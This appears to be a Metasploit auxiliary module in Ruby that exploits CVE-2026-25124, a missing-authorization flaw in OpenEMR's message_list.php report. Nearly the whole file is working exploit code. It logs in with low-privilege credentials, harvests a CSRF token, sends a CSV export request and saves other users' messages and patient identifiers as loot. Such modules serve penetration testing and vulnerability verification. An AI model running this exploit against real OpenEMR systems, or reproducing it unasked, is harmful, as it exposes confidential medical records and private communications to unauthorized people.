##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR prior to 8.0.0.
          interface/reports/message_list.php runs its message-list queries (all users'
          messages and patient identifiers) with no permission check; only a CSRF token
          gates it. A low-privilege user can export the full message list via
          form_csvexport=true, disclosing other users' messages and patient data.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('FROM_DATE', [true, 'Start date for the message list export', '2000-01-01']),
        OptString.new('TO_DATE', [true, 'End date for the message list export', '2100-12-31'])
      ]
    )
  end

  FAIL_MARKERS = [
    'login_screen.php',
    'not authorized',
    'Access denied',
    'csrfNotVerified',
    'Site ID is missing',
    'session timeout'
  ].freeze

  CONFIRM_MARKER = 'AMNDRLEAKx7'.freeze

  def body_failed?(body)
    return true if body.nil? || body.empty?

    FAIL_MARKERS.any? { |m| body.downcase.include?(m.downcase) }
  end

  def extract_csrf(body)
    return nil if body.nil? || body.empty?

    if (m = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/))
      return m[1]
    end
    if (m = body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/))
      return m[1]
    end

    nil
  end

  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    res.get_cookies
  end

  def do_login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    return nil unless res

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location.include?('login_screen.php') || location.include?('error=1') ||
       body.include?('login_screen.php') || body.include?('error=1')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    [cookies, location]
  end

  def finalize_session(cookies, location)
    unless location.to_s.include?('token_main')
      return nil
    end

    final_uri = location
    if location.start_with?('http')
      begin
        u = URI.parse(location)
        final_uri = u.path
        final_uri += "?#{u.query}" if u.query
      rescue URI::InvalidURIError
        final_uri = location
      end
    elsif !location.start_with?('/')
      final_uri = normalize_uri(target_uri.path, 'interface', 'main', location)
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => final_uri,
      'cookie' => cookies
    )
    return nil unless res

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?
    cookies
  end

  def fetch_csrf_token(cookies)
    # Prefer the vulnerable endpoint's own GET form.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    token = extract_csrf(res && res.body)
    return token if token

    # Fall back to dynamic_finder.php.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    extract_csrf(res && res.body)
  end

  def run
    print_status("Seeding PHP session at #{peer} ...")
    cookies = seed_session
    if cookies.nil?
      print_error('Failed to reach login_screen.php to seed the session.')
      return
    end

    print_status("Authenticating as '#{datastore['USERNAME']}' ...")
    login_result = do_login(cookies)
    if login_result.nil?
      print_error('Login failed (bad credentials or unexpected response).')
      return
    end
    cookies, location = login_result

    print_status('Finalizing two-phase login (token_main) ...')
    cookies = finalize_session(cookies, location)
    if cookies.nil?
      print_error('Login did not redirect to main.php?token_main (session not authenticated).')
      return
    end

    print_status('Retrieving CSRF token (csrf_token_form) ...')
    csrf = fetch_csrf_token(cookies)
    if csrf.nil? || csrf.empty?
      print_error('Could not obtain a CSRF token for the message_list.php endpoint.')
      return
    end
    print_good("Obtained CSRF token: #{csrf}")

    print_status('Sending CSV export request to message_list.php (no ACL expected) ...')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => {
        'csrf_token_form' => csrf,
        'form_refresh' => 'true',
        'form_csvexport' => 'true',
        'form_from_date' => datastore['FROM_DATE'],
        'form_to_date' => datastore['TO_DATE']
      }
    )

    unless res
      print_error('No response to the exploit request.')
      return
    end

    body = res.body.to_s

    if body_failed?(body)
      print_error('Response indicates failure (fail marker / session timeout / missing site / not authorized).')
      return
    end

    unless body.include?(CONFIRM_MARKER)
      print_error("Confirmation marker '#{CONFIRM_MARKER}' not found in response; target not confirmed vulnerable.")
      return
    end

    print_good("Vulnerable: disclosed message content containing marker '#{CONFIRM_MARKER}' with no authorization check.")

    snippet = body.lines.find { |l| l.include?(CONFIRM_MARKER) }
    print_good("Evidence: #{snippet.strip}") if snippet

    path = store_loot(
      'openemr.message_list.csv',
      res.headers['Content-Type'] || 'text/csv',
      rhost,
      body,
      'message_list.csv',
      'OpenEMR CVE-2026-25124 disclosed message list export'
    )
    print_good("Exported message list saved to: #{path}")

    report_vuln(
      host: rhost,
      port: rport,
      name: 'OpenEMR Message List Report Export Missing Authorization (CVE-2026-25124)',
      refs: references
    )
  end
end